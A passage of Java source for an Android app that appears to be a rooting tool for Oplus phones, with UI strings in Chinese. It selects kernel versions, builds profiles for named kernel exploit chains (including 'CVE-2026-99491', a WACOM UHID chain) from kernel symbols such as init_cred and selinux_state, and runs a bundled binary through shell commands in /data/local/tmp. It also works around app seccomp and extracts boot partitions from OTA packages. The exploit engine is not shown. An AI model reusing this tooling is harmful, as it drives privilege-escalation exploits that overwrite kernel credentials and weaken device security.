                LinearLayout.LayoutParams rklp = new LinearLayout.LayoutParams(
                        LinearLayout.LayoutParams.WRAP_CONTENT,
                        LinearLayout.LayoutParams.WRAP_CONTENT);
                rklp.topMargin = dp(2);
                rt.addView(rk, rklp);
                TextView del = label("删除", 11.5f, 0xFFFCA5A5);
                del.setPadding(dp(8), dp(4), dp(2), dp(4));
                del.setOnClickListener(new View.OnClickListener() {
                    @Override public void onClick(View v) {
                        if (f.delete()) {
                            Toast.makeText(MainActivity.this, "已删除", Toast.LENGTH_SHORT).show();
                            openKernelProfile();
                        }
                    }
                });
                row.addView(del);
            }
        }

        /* ---- 卡片 4：Root 管理器（自动适配） ---- */
        LinearLayout c4 = card();
        LinearLayout.LayoutParams c4lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c4lp.topMargin = dp(14);
        content.addView(c4, c4lp);
        c4.addView(label("Root 管理器（自动适配）", 15f, TEXT));
        String mv = "";
        try {
            PackageInfo mpi = getPackageManager().getPackageInfo(managerPkg, 0);
            mv = " v" + mpi.versionName;
        } catch (Throwable ignored) {}
        TextView mgr = label("检测到：" + managerPkg + mv, 12f, 0xFFD7E8F7);
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        mlp.topMargin = dp(8);
        c4.addView(mgr, mlp);
        TextView mgr2 = label("KSU 来源：设备管理器 " + managerPkg + mv, 11f, MUTED);
        LinearLayout.LayoutParams m2lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        m2lp.topMargin = dp(4);
        c4.addView(mgr2, m2lp);

        refreshKernelProfileTexts();
        return root;
    }

    /** 当前“目标内核”：设置里手动选了就用它，否则用设备内核。 */
    private String kpActiveRelease() {
        return kpSelected == null ? release : kpSelected;
    }

    /** 已导入的 profile 文件（任意类型），没有就 null。 */
    private File kpImportedProfile(String rel) {
        for (String suf : new String[]{".timer.kv", ".99491.json", ".143204.json", ".97935.profile"}) {
            File f = new File(kpStoreDir(), rel + suf);
            if (f.isFile()) return f;
        }
        return null;
    }

    /** 把“设置里选的内核”应用到首页：内核串、匹配引擎、对应漏洞、漏洞列表。 */
    private void applySelectedKernel(boolean refreshUi) {
        String rel = kpActiveRelease();
        match = findRelease(rel);
        options = buildOptions(match);
        if (options.isEmpty())
            options = buildImportedOptions(rel);
        selectedOption = 0;
        for (int i = 0; i < options.size(); i++) {
            if (options.get(i).available) { selectedOption = i; break; }
        }
        if (!refreshUi) return;
        if (kernelText != null) kernelText.setText(rel);
        if (kernelNote != null) {
            if (kpSelected == null) {
                kernelNote.setVisibility(View.GONE);
            } else {
                kernelNote.setVisibility(View.VISIBLE);
                kernelNote.setText("手动选择（设备内核 " + release + "）");
            }
        }
        if (vulnText != null) {
            java.util.LinkedHashSet<String> t = new java.util.LinkedHashSet<String>();
            for (Option o : options) t.add(o.title);
            StringBuilder sb = new StringBuilder();
            for (String x : t) { if (sb.length() > 0) sb.append(" · "); sb.append(x); }
            vulnText.setText("对应漏洞：" + (t.isEmpty() ? "未收录" : sb.toString()));
            vulnText.setTextColor(t.isEmpty() ? 0xFFFCA5A5 : 0xFF9BC7DE);
        }
        refreshEngineText();
        refreshExploitUi();
    }

    /* ---------- 导入的内核：无缝生成 99491 profile + 给出对应选项 ---------- */

    private static String kvGet(String kv, String key) {
        if (kv == null) return null;
        String pre = key + "=";
        for (String line : kv.split("\n")) {
            if (line.startsWith(pre)) return line.substring(pre.length()).trim();
        }
        return null;
    }

    /** "6.1.157-android14-11-o-g9f3e0d04f8d6" → "6.1" */
    private static String kpFamilyOf(String rel) {
        if (rel == null) return null;
        String ver = rel.split("-")[0];
        String[] p = ver.split("\\.");
        if (p.length < 2) return null;
        return p[0] + "." + p[1];
    }

    private String readAssetText(String name) {
        try {
            InputStream in = getAssets().open(name);
            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
            byte[] b = new byte[8192];
            int n;
            while ((n = in.read(b)) > 0) bo.write(b, 0, n);
            in.close();
            return new String(bo.toByteArray(), "UTF-8");
        } catch (Throwable t) {
            return null;
        }
    }

    /** 用内核家族模板 + bootprofile 的 kv 生成 99491 profile，存 <release>.99491.json。 */
    private void writeImported99491(String rel, String kv) {
        try {
            String fam = kpFamilyOf(rel);
            if (fam == null) return;
            String tpl = readAssetText("uhidroot_tpl_" + fam + ".json");
            if (tpl == null) return;
            org.json.JSONObject o = new org.json.JSONObject(tpl);
            o.put("release", rel);
            o.put("label", "in-app " + rel);
            o.put("verified", 0);
            String[] syms = {"sym_uhid_worker", "sym_ihe_default", "sym_inject_event",
                    "sym_selinux_state", "sym_init_cred", "sym_per_cpu_offset",
                    "sym_runqueues", "sym_input_dev_list"};
            int got = 0;
            for (String k : syms) {
                String v = kvGet(kv, k);
                if (v != null && !v.equals("0x0")) { o.put(k, v); got++; }
            }
            String cs = kvGet(kv, "cred_site_low21");
            if (cs != null && cs.startsWith("0x"))
                o.put("cred_site_low21", Long.parseLong(cs.substring(2), 16));
            if (got < 8) {
                append("[!] 99491 profile 跳过：8 个符号只拿到 " + got + " 个");
                return;
            }
            File dst = new File(kpStoreDir(), rel + ".99491.json");
            java.io.FileOutputStream fo = new java.io.FileOutputStream(dst);
            fo.write(o.toString(2).getBytes("UTF-8"));
            fo.close();
            append("[*] 已生成 99491 profile: " + dst.getName());
        } catch (Throwable t) {
            append("[!] 生成 99491 profile 失败: " + t);
        }
    }

    /** 没有内置 profile 的内核：用已导入的档出选项（98260 Timer / 99491）。 */
    private List<Option> buildImportedOptions(String rel) {
        List<Option> out = new ArrayList<Option>();
        File tk = new File(kpStoreDir(), rel + ".timer.kv");
        if (tk.isFile())
            out.add(timer("timer98260-imported", "Timer · 已导入 profile · " + rel));
        File u = new File(kpStoreDir(), rel + ".99491.json");
        if (u.isFile())
            out.add(new Option("cve99491-imported", "CVE-2026-99491 (实验)",
                    "WACOM UHID 链 · 已导入 99491 profile · " + rel,
                    "uhidroot", u.getAbsolutePath(), "", ""));
        return out;
    }

    private void refreshKernelProfileTexts() {
        if (kpCurText != null) {
            kpCurText.setText("当前：" + (kpSelected == null ? "自动适配（当前设备）" : kpSelected));
        }
        if (kpHitText != null) {
            String rel = kpActiveRelease();
            String[] row = findRelease(rel);
            File imp = kpImportedProfile(rel);
            String hit;
            String builtin = row == null ? null : (row[1] + " · " + row[2]);
            if (row != null && imp != null)
                hit = "命中：内置（" + builtin + "）+ 已导入 profile（导入优先）· "
                        + kpNameOf(imp);
            else if (row != null)
                hit = "命中：内置（" + builtin + "）";
            else if (imp != null)
                hit = "命中：已导入 profile · " + kpNameOf(imp);
            else
                hit = "命中：未匹配（需补充 profile → 导入 boot.img）";
            kpHitText.setText(hit);
            kpHitText.setTextColor(imp != null || row != null ? 0xFF6EE7B7 : 0xFFFCA5A5);
        }
    }

    private void showSelectKernelDialog() {
        final java.util.LinkedHashSet<String> set = new java.util.LinkedHashSet<String>();
        java.util.List<String> all = new java.util.ArrayList<String>();
        for (String[] row : MAP) set.add(row[0]);
        final java.util.Set<String> impSet = new java.util.HashSet<String>();
        for (File f : kpImported()) {
            String r0 = kpReleaseOf(f);
            impSet.add(r0);
            set.add(r0);
        }
        all.addAll(set);

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(22), dp(20), dp(22), dp(16));
        box.setBackground(roundedStroke(CARD, 22, CARD_STROKE));
        TextView tt = label("选择内核", 19f, TEXT);
        tt.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        box.addView(tt);

        ScrollView sv = new ScrollView(this);
        LinearLayout list = new LinearLayout(this);
        list.setOrientation(LinearLayout.VERTICAL);
        sv.addView(list);
        LinearLayout.LayoutParams svlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(420));
        svlp.topMargin = dp(12);
        box.addView(sv, svlp);

        final AlertDialog dlg[];
        dlg = new AlertDialog[1];

        TextView auto = label((kpSelected == null ? "✓ " : "") + "自动适配（当前设备）", 12.5f, ACCENT);
        auto.setPadding(dp(4), dp(10), dp(4), dp(10));
        auto.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                kpSelected = null;
                prefs.edit().remove("kp_selected").apply();
                if (dlg[0] != null) dlg[0].dismiss();
                applySelectedKernel(true);
                openKernelProfile();
            }
        });
        list.addView(auto);
        for (final String r : all) {
            boolean imported = impSet.contains(r);
            boolean builtin = kpBuiltinMatch(r);
            String tag = imported ? (builtin ? "（内置 + 手动导入）" : "（手动导入）") : "";
            TextView it = label((r.equals(kpSelected) ? "✓ " : "") + r + tag, 11.5f,
                    r.equals(kpSelected) ? ACCENT : 0xFFD7E8F7);
            it.setTypeface(Typeface.create("monospace", Typeface.NORMAL));
            it.setPadding(dp(4), dp(10), dp(4), dp(10));
            it.setOnClickListener(new View.OnClickListener() {
                @Override public void onClick(View v) {
                    kpSelected = r;
                    prefs.edit().putString("kp_selected", r).apply();
                    if (dlg[0] != null) dlg[0].dismiss();
                    applySelectedKernel(true);
                    openKernelProfile();
                }
            });
            list.addView(it);
        }

        dlg[0] = new AlertDialog.Builder(this).setView(box).create();
        dlg[0].show();
    }

    private void exportKernelProfile(String ver) {
        String rel = kpSelected != null ? kpSelected : release;
        File kv = new File(kpStoreDir(), rel + ".timer.kv");
        String body = kv.isFile() ? readTextFile(kv) : null;
        if (body == null || body.trim().isEmpty()) {
            /* 其它已导入的 profile（143204 / 97935）也允许导出 */
            File j = new File(kpStoreDir(), rel + ".143204.json");
            if (j.isFile()) body = readTextFile(j);
            File p = new File(kpStoreDir(), rel + ".97935.profile");
            if (body == null && p.isFile()) body = readTextFile(p);
        }
        if (body == null || body.trim().isEmpty()) {
            Toast.makeText(this, kpBuiltinMatch(rel)
                    ? "内置 profile 编译在引擎里；导入该内核的 boot.img 后可导出"
                    : "没有可导出的 profile（先导入 boot.img / JSON）",
                    Toast.LENGTH_LONG).show();
            return;
        }
        String name = "kprofile-" + rel + "-v" + ver + ".kv";
        try {
            ContentValues cv = new ContentValues();
            cv.put(MediaStore.MediaColumns.DISPLAY_NAME, name);
            cv.put(MediaStore.MediaColumns.MIME_TYPE, "text/plain");
            cv.put(MediaStore.MediaColumns.RELATIVE_PATH,
                    Environment.DIRECTORY_DOWNLOADS + "/OplusRootKProfile");
            Uri uri = getContentResolver().insert(
                    MediaStore.Downloads.EXTERNAL_CONTENT_URI, cv);
            if (uri != null) {
                OutputStream os = getContentResolver().openOutputStream(uri);
                if (os != null) {
                    os.write(body.getBytes("UTF-8"));
                    os.close();
                    Toast.makeText(this, "已导出: Download/OplusRootKProfile/" + name,
                            Toast.LENGTH_LONG).show();
                    return;
                }
            }
        } catch (Throwable t) {
            Toast.makeText(this, "导出失败: " + t, Toast.LENGTH_LONG).show();
            return;
        }
        Toast.makeText(this, "导出失败", Toast.LENGTH_SHORT).show();
    }

    private void pickKernelFile(int req) {
        try {
            Intent i = new Intent(Intent.ACTION_OPEN_DOCUMENT);
            i.addCategory(Intent.CATEGORY_OPENABLE);
            i.setType("*/*");
            startActivityForResult(i, req);
        } catch (Throwable t) {
            Toast.makeText(this, "打开文件选择器失败: " + t, Toast.LENGTH_SHORT).show();
        }
    }

    private String kpBpErr;

    private void copyLocal(File src, File dst) throws Exception {
        InputStream in = new FileInputStream(src);
        FileOutputStream out = new FileOutputStream(dst);
        byte[] buf = new byte[1 << 16];
        int n;
        while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        in.close();
        out.close();
    }

    /** 跑打包的 bootprofile 工具（零依赖 Rust 静态二进制）。
     *  优先走 Shizuku/shell：app 域的 seccomp 白名单里没有 getrandom / rseq，
     *  静态 glibc + Rust(std::HashMap) 一进 main 就会被 SIGSYS 杀掉。 */
    private String runBootprofile(File img) {
        kpBpErr = null;
        try {
            if (Shz.ready()) {
                File ext = new File(getExternalFilesDir(null), "kpota");
                if (!ext.exists()) ext.mkdirs();
                File imgExt = new File(ext, "boot.img");
                copyLocal(img, imgExt);
                String nd = getApplicationInfo().nativeLibraryDir;
                String cmd = "cp '" + nd + "/libbootprofile.so' /data/local/tmp/bootprofile 2>/dev/null; "
                        + "chmod 755 /data/local/tmp/bootprofile; "
                        + "cp '" + imgExt.getAbsolutePath() + "' /data/local/tmp/kp_boot.img "
                        + "&& /data/local/tmp/bootprofile /data/local/tmp/kp_boot.img --kv 2>/dev/null; "
                        + "echo __EXIT__$?";
                String out = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd},
                        new String[]{"PATH=/system/bin:/system/xbin", "HOME=/"}, "/");
                Shz.exec(new String[]{"/system/bin/sh", "-c",
                        "rm -f /data/local/tmp/kp_boot.img"}, new String[]{"PATH=/system/bin:/system/xbin", "HOME=/"}, "/");
                if (out != null && !out.contains("__ERR__")) {
                    int ci = out.indexOf("__EXIT__");
                    String body = ci > 0 ? out.substring(0, ci) : out;
                    if (body.contains("release=")) return body;
                    kpBpErr = "sh rc=" + (ci >= 0 ? out.substring(ci + 8).trim() : "?")
                            + " out=" + body.trim().replace("\n", " ").substring(0,
                                    Math.min(120, body.trim().length()));
                } else {
                    kpBpErr = "sh exec 失败";
                }
            }
        } catch (Throwable t) {
            kpBpErr = "sh: " + t;
        }
        try {
            File bp = new File(getApplicationInfo().nativeLibraryDir, "libbootprofile.so");
            if (!bp.isFile()) { kpBpErr = (kpBpErr == null ? "" : kpBpErr + " / ") + "没找到 libbootprofile.so"; return null; }
            ProcessBuilder pb = new ProcessBuilder(bp.getAbsolutePath(),
                    img.getAbsolutePath(), "--kv");
            pb.redirectErrorStream(false);
            /* 应用进程带 zygote 的 seccomp 过滤：rseq(293) 不在白名单里，
             * 静态 glibc 一进 main 就调它会被 TRAP 成 SIGSYS(159)。关掉 rseq。 */
            pb.environment().put("GLIBC_TUNABLES", "glibc.pthread.rseq=0");
            Process p = pb.start();
            BufferedReader br = new BufferedReader(
                    new InputStreamReader(p.getInputStream(), "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line).append('\n');
            br.close();
            int rc = p.waitFor();
            if (rc == 0 && sb.indexOf("release=") >= 0) return sb.toString();
            kpBpErr = (kpBpErr == null ? "" : kpBpErr + " / ") + "in-app rc=" + rc
                    + (rc == 159 ? "（SIGSYS: 被 app seccomp 杀掉，请用 3.03beta32 之后的 musl 版）" : "")
                    + (Shz.ready() ? "" : "（Shizuku 未就绪）")
                    + " out=" + sb.toString().trim().replace("\n", " ").substring(0,
                            Math.min(100, sb.toString().trim().length()));
            return null;
        } catch (Throwable t) {
            kpBpErr = (kpBpErr == null ? "" : kpBpErr + " / ") + "in-app: " + t;
            return null;
        }
    }

    private void doKernelProfileImport(final Uri uri, final boolean isImg) {
        try {
            File tmpDir = new File(getCacheDir(), "kpimport");
            if (!tmpDir.exists()) tmpDir.mkdirs();
            File tmp = new File(tmpDir, isImg ? "boot.img" : "profile.txt");
            InputStream is = getContentResolver().openInputStream(uri);
            if (is == null) throw new Exception("openInputStream 失败");
            FileOutputStream fos = new FileOutputStream(tmp);
            byte[] buf = new byte[1 << 16];
            int n;
            while ((n = is.read(buf)) > 0) fos.write(buf, 0, n);
            is.close();
            fos.close();

            String rel = null;
            if (isImg) {
                String out = runBootprofile(tmp);
                if (out == null) {
                    toastOnUi("bootprofile 执行失败"
                            + (kpBpErr == null ? "（文件不是 boot.img？）" : " / " + kpBpErr));
                    return;
                }
                for (String line : out.split("\n")) {
                    if (line.startsWith("release=")) rel = line.substring(8).trim();
                }
                if (rel == null || rel.isEmpty()) {
                    toastOnUi("解析结果里没有 release");
                    return;
                }
                File dst = new File(kpStoreDir(), rel + ".timer.kv");
                FileOutputStream o = new FileOutputStream(dst);
                o.write(out.getBytes("UTF-8"));
                o.close();
                toastOnUi("已导入 Timer profile: " + rel);
                writeImported99491(rel, out);
            } else {
                String txt = readTextFile(tmp);
                if (txt == null) { toastOnUi("读取文件失败"); return; }
                int ri = txt.indexOf("\"release\"");
                if (ri >= 0) {
                    int q1 = txt.indexOf('"', txt.indexOf(':', ri) + 1);
                    int q2 = q1 >= 0 ? txt.indexOf('"', q1 + 1) : -1;
                    if (q1 > 0 && q2 > q1) rel = txt.substring(q1 + 1, q2).trim();
                } else if (txt.contains("release=")) {
                    for (String line : txt.split("\n")) {
                        if (line.startsWith("release=")) rel = line.substring(8).trim();
                    }
                }
                if (rel == null || rel.isEmpty()) { toastOnUi("未找到 release 字段"); return; }
                String kind = (txt.contains("97935") || txt.contains("profile.name="))
                        ? ".97935.profile" : ".143204.json";
                File dst = new File(kpStoreDir(), rel + kind);
                FileOutputStream o = new FileOutputStream(dst);
                o.write(txt.getBytes("UTF-8"));
                o.close();
                toastOnUi("已导入 " + (kind.endsWith("json") ? "143204" : "97935")
                        + " profile: " + rel);
            }
            runOnUiThread(new Runnable() {
                @Override public void run() { openKernelProfile(); }
            });
        } catch (Throwable t) {
            toastOnUi("导入失败: " + t);
        }
    }

    /** 当前内核有已导入的 timer profile 时推到 /data/local/tmp 并返回要加的环境变量。 */
    private String kpTimerEnv(String[] baseEnv) {
        try {
            File f = new File(kpStoreDir(), kpActiveRelease() + ".timer.kv");
            if (!f.isFile()) return "";
            String kv = readTextFile(f);
            if (kv == null || kv.trim().isEmpty()) return "";
            String cmd = "cat > /data/local/tmp/kprofile.kv <<'OPLUS_KP_EOF'\n"
                    + kv + (kv.endsWith("\n") ? "" : "\n")
                    + "OPLUS_KP_EOF\nchmod 644 /data/local/tmp/kprofile.kv";
            String out = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd}, baseEnv, "/");
            if (out != null && !out.contains("__ERR__")) {
                append("[*] 使用已导入的内核 profile: " + f.getName());
                return " KPROFILE_FILE=/data/local/tmp/kprofile.kv";
            }
        } catch (Throwable ignored) {}
        return "";
    }

    /** 设置页的大号按钮（和 GhostKey 那套 pill 按钮同尺寸）。 */
    private Button kpButton(String text, boolean primary) {
        Button b = pillButton(text, primary);
        b.setTextSize(15.5f);
        b.setPadding(dp(16), 0, dp(16), 0);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        return b;
    }

    /* ---------- 从 OTA 链接推导：HTTP Range 读 payload.bin → boot 分区 → profile ---------- */

    private HttpURLConnection otaOpen(String url, String range) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(20000);
        c.setReadTimeout(60000);
        c.setInstanceFollowRedirects(true);
        c.setRequestProperty("User-Agent", "okhttp/3.12.12");
        c.setRequestProperty("userId", "oplus-ota|16002018");
        if (range != null) c.setRequestProperty("Range", range);
        return c;
    }

    private long otaTotal(String url) throws Exception {
        HttpURLConnection c = otaOpen(url, "bytes=0-0");
        int code = c.getResponseCode();
        String cr = c.getHeaderField("Content-Range");
        long total = -1;
        if (code == 206 && cr != null && cr.indexOf('/') > 0) {
            total = Long.parseLong(cr.substring(cr.lastIndexOf('/') + 1).trim());
        } else {
            total = c.getContentLengthLong();
        }
        c.disconnect();
        return total;
    }

    private byte[] otaRange(String url, long start, long end) throws Exception {
        long want = end - start + 1;
        if (want <= 0) return new byte[0];
        if (want > (24L << 20)) throw new Exception("range 太大");
        HttpURLConnection c = otaOpen(url, "bytes=" + start + "-" + end);
        int code = c.getResponseCode();
        if (code != 206 && code != 200) throw new Exception("HTTP " + code);
        InputStream in = c.getInputStream();
        java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[1 << 16];
        int n;
        while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
        in.close();
        c.disconnect();
        return bo.toByteArray();
    }

    private byte[] otaRead(String url, long off, int n) throws Exception {
        java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        long pos = off;
        int left = n;
        while (left > 0) {
            int chunk = (int) Math.min(8L << 20, (long) left);
            byte[] p = otaRange(url, pos, pos + chunk - 1);
            if (p.length == 0) break;
            bo.write(p, 0, p.length);
            pos += p.length;
            left -= p.length;
        }
        return bo.toByteArray();
    }

    private static long le32(byte[] b, int o) {
        return (b[o] & 0xffL) | ((b[o + 1] & 0xffL) << 8)
                | ((b[o + 2] & 0xffL) << 16) | ((b[o + 3] & 0xffL) << 24);
    }

    private static long le64(byte[] b, int o) {
        return le32(b, o) | (le32(b, o + 4) << 32);
    }

    private static long be32(byte[] b, int o) {
        return ((b[o] & 0xffL) << 24) | ((b[o + 1] & 0xffL) << 16)
                | ((b[o + 2] & 0xffL) << 8) | (b[o + 3] & 0xffL);
    }

    private static long be64(byte[] b, int o) {
        return (be32(b, o) << 32) | be32(b, o + 4);
    }

    private static final class PbField {
        int num, wire;
        long val;
        byte[] bytes;
    }

    private static long pbVarint(byte[] d, int[] p) {
        long v = 0;
        int s = 0;
        while (true) {
            int b = d[p[0]++] & 0xff;
            v |= (long) (b & 0x7f) << s;
            if (b < 0x80) return v;
            s += 7;
            if (s > 63) throw new RuntimeException("varint too long");
        }
    }

    private static java.util.List<PbField> pbFields(byte[] d, int off, int len) {
        java.util.List<PbField> out = new java.util.ArrayList<PbField>();
        int[] p = { off };
        int end = off + len;
        while (p[0] < end) {
            long tag = pbVarint(d, p);
            PbField f = new PbField();
            f.num = (int) (tag >> 3);
            f.wire = (int) (tag & 7);
            if (f.wire == 0) {
                f.val = pbVarint(d, p);
            } else if (f.wire == 2) {
                int l = (int) pbVarint(d, p);
                f.bytes = java.util.Arrays.copyOfRange(d, p[0], p[0] + l);
                p[0] += l;
            } else if (f.wire == 1) {
                p[0] += 8;
            } else if (f.wire == 5) {
                p[0] += 4;
            } else {
                break;
            }
            out.add(f);
        }
        return out;
    }

    private void showOtaDialog() {
        final LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(22), dp(20), dp(22), dp(16));
        box.setBackground(roundedStroke(CARD, 22, CARD_STROKE));
        TextView tt = label("从 OTA 链接推导", 19f, TEXT);
        tt.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        box.addView(tt);
        TextView tip = label("粘贴 OTA 全量包的直链（zip 里带 payload.bin）。"
                + "只发 HTTP Range 请求读需要的几 MB，不下载整包；"
                + "解析 boot 分区后自动生成 profile。", 11.5f, MUTED);
        tip.setLineSpacing(dp(3), 1f);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        tlp.topMargin = dp(8);
        box.addView(tip, tlp);

        final android.widget.EditText urlIn = new android.widget.EditText(this);
        urlIn.setHint("https://…ota…zip");
        urlIn.setHintTextColor(0xFF5D7C95);
        urlIn.setTextColor(TEXT);
        urlIn.setTextSize(13f);
        urlIn.setSingleLine(true);
        urlIn.setInputType(android.text.InputType.TYPE_CLASS_TEXT
                | android.text.InputType.TYPE_TEXT_VARIATION_URI);
        urlIn.setBackground(roundedStroke(0xFF08131F, 14, 0xFF172C3F));
        urlIn.setPadding(dp(14), dp(11), dp(14), dp(11));
        LinearLayout.LayoutParams ulp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        ulp.topMargin = dp(12);
        box.addView(urlIn, ulp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(14);
        box.addView(row, rlp);
        TextView cancel = dialogButton("取消", MUTED, 0xFF163047, false);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 0.8f);
        clp.rightMargin = dp(10);
        row.addView(cancel, clp);
        TextView go = dialogButton("开始推导", 0xFF04201C, ACCENT, true);
        row.addView(go, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1.4f));

        final AlertDialog dlg = new AlertDialog.Builder(this).setView(box).create();
        cancel.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { dlg.dismiss(); }
        });
        go.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                final String u = urlIn.getText().toString().trim();
                if (u.isEmpty()) {
                    Toast.makeText(MainActivity.this, "请先填 OTA 链接", Toast.LENGTH_SHORT).show();
                    return;
                }
                dlg.dismiss();
                new Thread(new Runnable() {
                    @Override public void run() { doOtaDerive(u); }
                }, "kp-ota").start();
            }
        });
        dlg.show();
    }

    private void doOtaDerive(final String url) {
        try {
            toastOnUi("OTA 推导：读取文件信息…");
            long total = otaTotal(url);
            if (total <= 0) throw new Exception("拿不到文件大小（链接无效或服务器不支持 Range）");

            long tailLen = Math.min(total, 70000L);
            byte[] tail = otaRead(url, total - tailLen, (int) tailLen);
            int eocd = -1;
            for (int i = tail.length - 22; i >= 0; i--) {
                if (tail[i] == 'P' && tail[i + 1] == 'K'
                        && tail[i + 2] == 5 && tail[i + 3] == 6) { eocd = i; break; }
            }
            if (eocd < 0) throw new Exception("找不到 zip EOCD（不是 zip？）");
            long cdSize = le32(tail, eocd + 12);
            long cdOff = le32(tail, eocd + 16);
            if (cdOff == 0xFFFFFFFFL || cdSize == 0xFFFFFFFFL) {
                int loc = eocd - 20;
                if (loc < 0 || tail[loc] != 'P' || tail[loc + 3] != 7)
                    throw new Exception("缺 zip64 locator");
                long z64 = le64(tail, loc + 8);
                byte[] z = otaRead(url, z64, 56);
                if (z.length < 56 || z[0] != 'P' || z[3] != 6)
                    throw new Exception("zip64 EOCD 不对");
                cdSize = le64(z, 40);
                cdOff = le64(z, 48);
            }
            if (cdSize <= 0 || cdSize > (24L << 20)) throw new Exception("central directory 大小异常");

            byte[] cd = otaRead(url, cdOff, (int) cdSize);
            long lho = -1, cszF = -1;
            int method = -1;
            int p = 0;
            while (p + 46 <= cd.length) {
                if (!(cd[p] == 'P' && cd[p + 1] == 'K' && cd[p + 2] == 1 && cd[p + 3] == 2)) break;
                int m = (cd[p + 10] & 0xff) | ((cd[p + 11] & 0xff) << 8);
                long csz = le32(cd, p + 20);
                long usz = le32(cd, p + 24);
                int nlen = (cd[p + 28] & 0xff) | ((cd[p + 29] & 0xff) << 8);
                int elen = (cd[p + 30] & 0xff) | ((cd[p + 31] & 0xff) << 8);
                int clen = (cd[p + 32] & 0xff) | ((cd[p + 33] & 0xff) << 8);
                long lo = le32(cd, p + 42);
                String name = new String(cd, p + 46, nlen, "UTF-8");
                if (csz == 0xFFFFFFFFL || lo == 0xFFFFFFFFL || usz == 0xFFFFFFFFL) {
                    int ep = p + 46 + nlen;
                    int eend = ep + elen;
                    while (ep + 4 <= eend) {
                        int id = (cd[ep] & 0xff) | ((cd[ep + 1] & 0xff) << 8);
                        int sz = (cd[ep + 2] & 0xff) | ((cd[ep + 3] & 0xff) << 8);
                        if (id == 1) {
                            int q = ep + 4;
                            if (usz == 0xFFFFFFFFL) { usz = le64(cd, q); q += 8; }
                            if (csz == 0xFFFFFFFFL) { csz = le64(cd, q); q += 8; }
                            if (lo == 0xFFFFFFFFL) { lo = le64(cd, q); q += 8; }
                            break;
                        }
                        ep += 4 + sz;
                    }
                }
                if (name.equals("payload.bin") || name.endsWith("/payload.bin")) {
                    method = m; cszF = csz; lho = lo;
                }
                p += 46 + nlen + elen + clen;
            }
            if (lho < 0) throw new Exception("zip 里没有 payload.bin");
            if (method != 0) throw new Exception("payload.bin 不是 STORE（method=" + method + "）");

            byte[] lh = otaRead(url, lho, 30);
            if (lh.length < 30 || lh[0] != 'P' || lh[3] != 4) throw new Exception("local header 不对");
            int lnlen = (lh[26] & 0xff) | ((lh[27] & 0xff) << 8);
            int lelen = (lh[28] & 0xff) | ((lh[29] & 0xff) << 8);
            long dataOff = lho + 30 + lnlen + lelen;

            byte[] ph = otaRead(url, dataOff, 24);
            if (ph.length < 24 || ph[0] != 'C' || ph[1] != 'r' || ph[2] != 'A' || ph[3] != 'U')
                throw new Exception("payload 魔数不对");
            long ver = be64(ph, 4);
            long msize = be64(ph, 12);
            long ssize = be32(ph, 20);
            if (ver < 2) ssize = 0;
            if (msize <= 0 || msize > (64L << 20)) throw new Exception("manifest 大小异常");
            long dataBase = dataOff + 24 + msize + ssize;

            byte[] man = otaRead(url, dataOff + 24, (int) msize);

            long blockSize = 4096;
            byte[] bootPart = null;
            for (PbField f : pbFields(man, 0, man.length)) {
                if (f.num == 3 && f.wire == 0) blockSize = f.val;
                else if (f.num == 13 && f.wire == 2) {
                    String nm = null;
                    for (PbField g : pbFields(f.bytes, 0, f.bytes.length)) {
                        if (g.num == 1 && g.wire == 2) nm = new String(g.bytes, "UTF-8");
                    }
                    if ("boot".equals(nm)) bootPart = f.bytes;
                }
            }
            if (bootPart == null) throw new Exception("manifest 里没有 boot 分区");

            long newSize = 0;
            java.util.List<byte[]> ops = new java.util.ArrayList<byte[]>();
            for (PbField f : pbFields(bootPart, 0, bootPart.length)) {
                if (f.num == 8 && f.wire == 2) ops.add(f.bytes);
                else if (f.num == 7 && f.wire == 2) {
                    for (PbField g : pbFields(f.bytes, 0, f.bytes.length)) {
                        if (g.num == 1 && g.wire == 0) newSize = g.val;
                    }
                }
            }
            if (newSize <= 0 || newSize > (512L << 20)) throw new Exception("boot 分区大小异常: " + newSize);
            byte[] img = new byte[(int) newSize];

            for (byte[] opr : ops) {
                int type = 0;
                long doff = 0, dlen = 0;
